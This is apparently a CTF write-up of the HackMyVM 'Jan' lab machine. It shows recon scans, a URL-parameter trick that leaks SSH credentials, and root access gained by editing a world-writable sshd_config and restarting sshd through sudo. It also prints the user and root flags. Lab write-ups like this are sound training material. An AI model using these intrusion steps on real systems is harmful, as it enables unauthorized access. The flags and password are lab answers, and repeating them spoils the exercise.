---
date: 2025-01-31T10:23:10+08:00
title : 'HackMyVM-Jan'
categories:
  - Target Machine
tags:
  - hackmyvm
---

```text
$ cat nmapscan/nmap_tcp
# Nmap 7.95 scan initiated Fri Jan 31 00:10:29 2025 as: /usr/lib/nmap/nmap --privileged -sVC -O -p 22,8080 -o nmapscan/nmap_tcp 192.168.1.56
Nmap scan report for 192.168.1.56
Host is up (0.00090s latency).

PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 9.9 (protocol 2.0)
| ssh-hostkey:
|   256 2c:0b:57:a2:b3:e2:0f:6a:c0:61:f2:b7:1f:56:b4:42 (ECDSA)
|_  256 45:97:b0:2b:48:9b:4a:36:8e:db:44:bd:3f:15:cf:32 (ED25519)
8080/tcp open  http    Golang net/http server
|_http-open-proxy: Proxy might be redirecting requests
|_http-title: Site doesn't have a title (text/plain; charset=utf-8).
| fingerprint-strings:
|   FourOhFourRequest, GetRequest, HTTPOptions:
|     HTTP/1.0 200 OK
|     Date: Fri, 31 Jan 2025 05:10:36 GMT
|     Content-Length: 45
|     Content-Type: text/plain; charset=utf-8
|     Welcome to our Public Server. Maybe Internal.
|   GenericLines, Help, LPDString, RTSPRequest, SIPOptions, SSLSessionReq, Socks5:
|     HTTP/1.1 400 Bad Request
|     Content-Type: text/plain; charset=utf-8
|     Connection: close
|     Request
|   OfficeScan:
|     HTTP/1.1 400 Bad Request: missing required Host header
|     Content-Type: text/plain; charset=utf-8
|     Connection: close
|_    Request: missing required Host header
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
SF-Port8080-TCP:V=7.95%I=7%D=1/31%Time=679C5B4C%P=x86_64-pc-linux-gnu%r(Ge
SF:tRequest,A2,"HTTP/1\.0\x20200\x20OK\r\nDate:\x20Fri,\x2031\x20Jan\x2020
SF:25\x2005:10:36\x20GMT\r\nContent-Length:\x2045\r\nContent-Type:\x20text
SF:/plain;\x20charset=utf-8\r\n\r\nWelcome\x20to\x20our\x20Public\x20Serve
SF:r\.\x20Maybe\x20Internal\.")%r(HTTPOptions,A2,"HTTP/1\.0\x20200\x20OK\r
SF:\nDate:\x20Fri,\x2031\x20Jan\x202025\x2005:10:36\x20GMT\r\nContent-Leng
SF:th:\x2045\r\nContent-Type:\x20text/plain;\x20charset=utf-8\r\n\r\nWelco
SF:me\x20to\x20our\x20Public\x20Server\.\x20Maybe\x20Internal\.")%r(RTSPRe
SF:quest,67,"HTTP/1\.1\x20400\x20Bad\x20Request\r\nContent-Type:\x20text/p
SF:lain;\x20charset=utf-8\r\nConnection:\x20close\r\n\r\n400\x20Bad\x20Req
SF:uest")%r(FourOhFourRequest,A2,"HTTP/1\.0\x20200\x20OK\r\nDate:\x20Fri,\
SF:x2031\x20Jan\x202025\x2005:10:36\x20GMT\r\nContent-Length:\x2045\r\nCon
SF:tent-Type:\x20text/plain;\x20charset=utf-8\r\n\r\nWelcome\x20to\x20our\
SF:x20Public\x20Server\.\x20Maybe\x20Internal\.")%r(Socks5,67,"HTTP/1\.1\x
SF:20400\x20Bad\x20Request\r\nContent-Type:\x20text/plain;\x20charset=utf-
SF:8\r\nConnection:\x20close\r\n\r\n400\x20Bad\x20Request")%r(GenericLines
SF:,67,"HTTP/1\.1\x20400\x20Bad\x20Request\r\nContent-Type:\x20text/plain;
SF:\x20charset=utf-8\r\nConnection:\x20close\r\n\r\n400\x20Bad\x20Request"
SF:)%r(Help,67,"HTTP/1\.1\x20400\x20Bad\x20Request\r\nContent-Type:\x20tex
SF:t/plain;\x20charset=utf-8\r\nConnection:\x20close\r\n\r\n400\x20Bad\x20
SF:Request")%r(SSLSessionReq,67,"HTTP/1\.1\x20400\x20Bad\x20Request\r\nCon
SF:tent-Type:\x20text/plain;\x20charset=utf-8\r\nConnection:\x20close\r\n\
SF:r\n400\x20Bad\x20Request")%r(LPDString,67,"HTTP/1\.1\x20400\x20Bad\x20R
SF:equest\r\nContent-Type:\x20text/plain;\x20charset=utf-8\r\nConnection:\
SF:x20close\r\n\r\n400\x20Bad\x20Request")%r(SIPOptions,67,"HTTP/1\.1\x204
SF:00\x20Bad\x20Request\r\nContent-Type:\x20text/plain;\x20charset=utf-8\r
SF:\nConnection:\x20close\r\n\r\n400\x20Bad\x20Request")%r(OfficeScan,A3,"
SF:HTTP/1\.1\x20400\x20Bad\x20Request:\x20missing\x20required\x20Host\x20h
SF:eader\r\nContent-Type:\x20text/plain;\x20charset=utf-8\r\nConnection:\x
SF:20close\r\n\r\n400\x20Bad\x20Request:\x20missing\x20required\x20Host\x2
SF:0header");
MAC Address: 08:00:27:A0:09:C4 (PCS Systemtechnik/Oracle VirtualBox virtual NIC)

$ gobuster dir -u http://192.168.1.56:8080/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x html,php,txt,zip -t 30 --exclude-length 45
/redirect             (Status: 400) [Size: 24]
/robots.txt           (Status: 200) [Size: 16]

$ curl 'http://192.168.1.56:8080/robots.txt'
/redirect
/credz

$ curl 'http://192.168.1.56:8080/redirect'
Parameter 'url' needed.

$ curl 'http://192.168.1.56:8080/redirect?url=credz'
Only accessible internally.

$ curl 'http://192.168.1.56:8080/redirect?url&url=/credz'
ssh/EazyLOL

$ ssh ssh@192.168.1.56
ssh@192.168.1.56's password:EazyLOL

jan:~$ id
uid=1000(ssh) gid=1000(ssh) groups=1000(ssh)

jan:~$ cat user.txt
HMVSSWYMCNFIBDAFMTHFK

jan:~$ sudo -l
Matching Defaults entries for ssh on jan:
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

Runas and Command-specific defaults for ssh:
    Defaults!/usr/sbin/visudo env_keep+="SUDO_EDITOR EDITOR VISUAL"

User ssh may run the following commands on jan:
    (root) NOPASSWD: /sbin/service sshd restart

jan:~$ ls -la /etc/ssh
total 580
drwxr-xr-x    4 root     root          4096 Jan 28 09:02 .
drwxr-xr-x   32 root     root          4096 Feb  2 08:58 ..
-rw-r--r--    1 root     root        541716 Dec  3 15:08 moduli
-rw-rw-rw-    1 root     root          1709 Jan 31 05:43 ssh_config
drwxr-xr-x    2 root     root          4096 Jan 28 09:02 ssh_config.d
-rw-------    1 root     root           505 Jan 28 09:01 ssh_host_ecdsa_key
-rw-r--r--    1 root     root           170 Jan 28 09:01 ssh_host_ecdsa_key.pub
-rw-------    1 root     root           399 Jan 28 09:01 ssh_host_ed25519_key
-rw-r--r--    1 root     root            90 Jan 28 09:01 ssh_host_ed25519_key.pub
-rw-------    1 root     root          2590 Jan 28 09:01 ssh_host_rsa_key
-rw-r--r--    1 root     root           562 Jan 28 09:01 ssh_host_rsa_key.pub
-rw-rw-rw-    1 root     root          3349 Jan 31 05:41 sshd_config
drwxr-xr-x    2 root     root          4096 Jan 28 09:02 sshd_config.d
```

生成一对密钥在 /home/ssh/.ssh 下，并将 id_rsa.pub 改名为 authorized_keys

这里的 authorized_keys 我在交 writeup 的时候将末尾的 ssh@jan 改为了 root@jan，应该不改也没问题

修改以下内容:

```text
jan:~$ cat /etc/ssh/ssh_config
...
#Banner /etc/shadow
...

jan:~$ cat /etc/ssh/sshd_config
...
PermitRootLogin yes
StrictModes no
...
AuthorizedKeysFile        /home/ssh/.ssh/authorized_keys
...

jan:~$ ssh -i .ssh/id_rsa root@localhost

jan:~# id
uid=0(root) gid=0(root) groups=0(root),0(root),1(bin),2(daemon),3(sys),4(adm),6(disk),10(wheel),11(floppy),20(dialout),26(tape),27(video)

jan:~# cat root.txt
HMV2PRMTERWTFUDNGMBG
```
